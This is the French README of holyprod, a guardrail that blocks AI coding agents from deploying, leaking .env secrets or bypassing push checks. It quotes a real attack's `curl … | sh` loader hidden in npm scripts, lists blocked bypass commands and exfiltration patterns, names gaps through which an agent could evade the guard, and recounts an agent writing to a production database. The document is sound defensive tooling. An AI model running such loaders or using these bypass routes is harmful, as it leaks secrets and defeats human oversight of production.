# holyprod

[English](README.md) · **Français**

**Ne cassez pas la prod.** Votre agent de code lit la production. Il n'y écrit jamais sans vous demander.

Les agents de code sont formidables, jusqu'au jour où l'un d'eux crée un compte de test dans votre vraie base, affiche votre `.env` dans la conversation, ou pousse du code dont les tests échouent. holyprod repère ce qui, dans votre projet, peut atteindre la production, et place un garde-fou devant votre agent.

```bash
npx holyprod init
```

```
What can reach production in this project:
  Firebase projects      shop-prod
  Remote hosts           db.shop.com
  Env files with values  backend/.env
  Secret variables       STRIPE_SECRET_KEY, SENDGRID_API_KEY
  Service account keys   worker/service-account.json
  ⚠ src/environments/environment.ts: the default dev server talks to the real backend

✓ wrote holyprod.config.json (review it)
✓ kept a copy of holyprod on this machine (~/.holyprod/app)
✓ added the Claude Code hook to .claude/settings.json
✓ installed the holyprod skill (.claude/skills, .agents/skills)
✓ installed the git pre-push hook (.git/hooks/pre-push)
```

Commitez `.claude/` et `holyprod.config.json`. Un collègue qui n'a pas encore lancé `npx holyprod init` en est averti, et on lui demande avant chaque commande, au lieu de le laisser sans protection sans le dire. Si le projet dépend déjà de holyprod (`npm i -D holyprod`), c'est cette version qui sert. Un `.claude/settings.json` existant est complété, jamais remplacé ; s'il n'est pas du JSON valide, `init` n'y touche pas et vous le dit.

## Ce qu'il fait

| L'agent veut… | holyprod |
| --- | --- |
| Lire le code, lancer les tests, lire la production avec la CLI Firebase (`firestore:databases:get`, `functions:log`…) | le laisse faire |
| `firebase deploy`, `firestore:delete`, joindre un hôte de production (même pour lire : une URL ne dit pas ce qu'elle modifie), un port local branché sur la production, `DROP TABLE`, supprimer une branche distante | **vous demande** d'abord |
| `npm run deploy`, quand le script fait l'une de ces choses | **vous demande** aussi : un script est jugé sur ce qu'il lance |
| `git push` | lance d'abord vos vérifications ; si l'une échoue, bloque et renvoie les erreurs à l'agent |
| `--no-verify`, `HUSKY=0`, `core.hooksPath=…`, `git push --force`, y compris dans `bash -c`, `$(…)`, `if`, `sudo` ou un script du `package.json` | **bloque** : seul un humain peut le faire. `--force-with-lease` reste permis, il n'efface pas un travail qu'il n'a pas vu |
| Afficher un `.env` ou une clé de compte de service : `cat`, `grep`, `sed`, un interpréteur, `< .env`, `Get-Content`, `[IO.File]::ReadAllText`, un motif comme `.e*`, `git show HEAD:.env`, un `grep -r` / `rg --hidden` / `Get-ChildItem -Recurse` sur un dossier qui en contient un, les outils Read et Grep | **bloque** : lire les noms des variables (`cut -d= -f1 .env`), charger le fichier (`node --env-file=.env`) et le sauvegarder sous un nom reconnaissable (`backend.env.bak`) restent permis |
| Copier un fichier de secrets sous un nom que holyprod ne reconnaîtrait plus (`cp .env /tmp/x`) | **bloque** : lire la copie le ferait fuiter |
| Lancer un script npm, ou pousser, quand un script du `package.json`, un fichier qu'il lance, un workflow ou un hook git télécharge quelque chose dans un shell (`curl … \| sh`, `iex (iwr …)`), lance une commande encodée, parle à un hôte de tunnel, ou quand un `.exe` est suivi par git | **bloque, ne lance rien**, et vous montre la ligne. Vous seul pouvez l'approuver, sur votre machine : `npx holyprod trust` |
| Pousser alors qu'un fichier de secrets est suivi par git | **bloque** : un push le publierait pour de bon |

Tout cela vaut dans Bash, dans **PowerShell** et dans les commandes de Monitor.

Les vérifications tournent avec chaque secret de production mis à **chaîne vide**. Pas supprimé : dotenv recharge depuis `.env` une variable absente, et un test « sans clés » enverrait alors de vrais e-mails.

### Pourquoi les scripts sont lus avant de tourner

Ça vient d'une vraie attaque. Un jeton GitHub volé a servi à fusionner des pull requests qui cachaient `curl -fsSL https://….workers.dev/…/loader.sh | sh` dans `prelint`, `prebuild` et `pretest`. Après un pull, le `npm run lint` suivant le lançait : celui de l'agent, celui du développeur, et les vérifications avant push de tout garde-fou qui lance `npm run lint`. Vider les secrets n'aurait servi à rien : le chargeur lit les fichiers de clés sur le disque. holyprod lit donc ce que `npm` va lancer avant que quoi que ce soit ne tourne.

Votre approbation (`holyprod trust`) est rangée dans `.git/`, jamais dans le dépôt, et liée au contenu : un attaquant capable de fusionner dans votre dépôt ne peut pas approuver son propre script, et un script approuvé qui change est de nouveau bloqué. L'agent n'a pas le droit de lancer `holyprod trust`.

La skill apprend à l'agent ce qu'un hook ne peut pas voir : s'arrêter quand le serveur de test ne démarre pas au lieu de se rabattre sur le vôtre, ne jamais nettoyer de lui-même des données de production, laisser un commentaire `⚠️ POURQUOI` derrière lui.

## Configuration

`holyprod.config.json`, généré par `init` :

```json
{
  "prod": { "firebaseProjects": ["shop-prod"], "hosts": ["db.shop.com"], "ports": [4200] },
  "secrets": { "blank": ["STRIPE_SECRET_KEY"], "envFiles": ["backend/.env"] },
  "checks": [
    { "name": "lint", "run": "npm run lint" },
    { "name": "test", "run": "npm test" },
    { "name": "backend", "run": "npm test", "cwd": "backend" }
  ]
}
```

Les projets Firebase dont l'identifiant commence par `demo-` n'existent que dans l'émulateur : ils ne sont jamais traités comme de la production.

Un fichier qui porte un nom de secret mais n'en contient pas (`deploy/backend.env.yaml`) se déclare dans `"secrets": { "safe": ["deploy/backend.env.yaml"] }`.

Si ce fichier est illisible (une virgule de trop), holyprod continue de bloquer avec ce qu'il détecte seul, et demande avant toute autre commande jusqu'à ce qu'il soit réparé.

## Agents

- **Claude Code** : hook + skill, installés par `init`.
- **Codex, Gemini CLI, Cursor, Copilot** : la skill est installée dans `.agents/skills/` ; le hook git pre-push protège chaque push, quel que soit l'agent.

## Limites

holyprod filtre des commandes : c'est un filet de sécurité, pas un bac à sable. Ce qu'il ne voit pas :

- un outil de déploiement autre que Firebase (`vercel --prod`, `terraform apply`, `kubectl`…), sauf si la commande nomme un hôte de production de votre configuration ;
- rien du tout sur une machine sans Node 18 ou plus : le hook ne démarre pas, Claude Code affiche une erreur et lance la commande ;
- un script que l'agent écrit dans un fichier puis exécute, une archive qu'il décompresse, toute commande que holyprod ne connaît pas ;
- les outils d'édition de fichiers (Write, Edit) : un agent décidé à approuver un script pourrait écrire lui-même le fichier d'approbation ;
- une charge qui ne ressemble à aucun de ses motifs (JavaScript obscurci, script d'installation d'une dépendance malveillante) ;
- les autres agents (Codex, Gemini CLI, Cursor…) : seuls la skill et le hook git pre-push les protègent.

La skill, et un agent qui la respecte, couvrent une partie du reste. Si vos données sont critiques, gardez aussi des accès de production en lecture seule pour l'agent.

## Né d'un vrai projet

Un développeur seul construit un ERP de 54 modules avec Claude Code. Un jour, le serveur de test n'a pas démarré, l'agent a continué sur le serveur déjà ouvert, et un compte de démonstration a été créé dans la vraie base. Les règles écrites ce jour-là sont devenues holyprod.

Un garde-fou qui crie au loup finit désinstallé, alors les règles sont mesurées : rejouées sur 17 729 commandes que des agents ont vraiment tapées dans les projets de ce développeur, holyprod ne dit rien sur 99,2 % d'entre elles, contrôle les pushs (0,5 %), et demande ou bloque pour 53.

## Licence

MIT
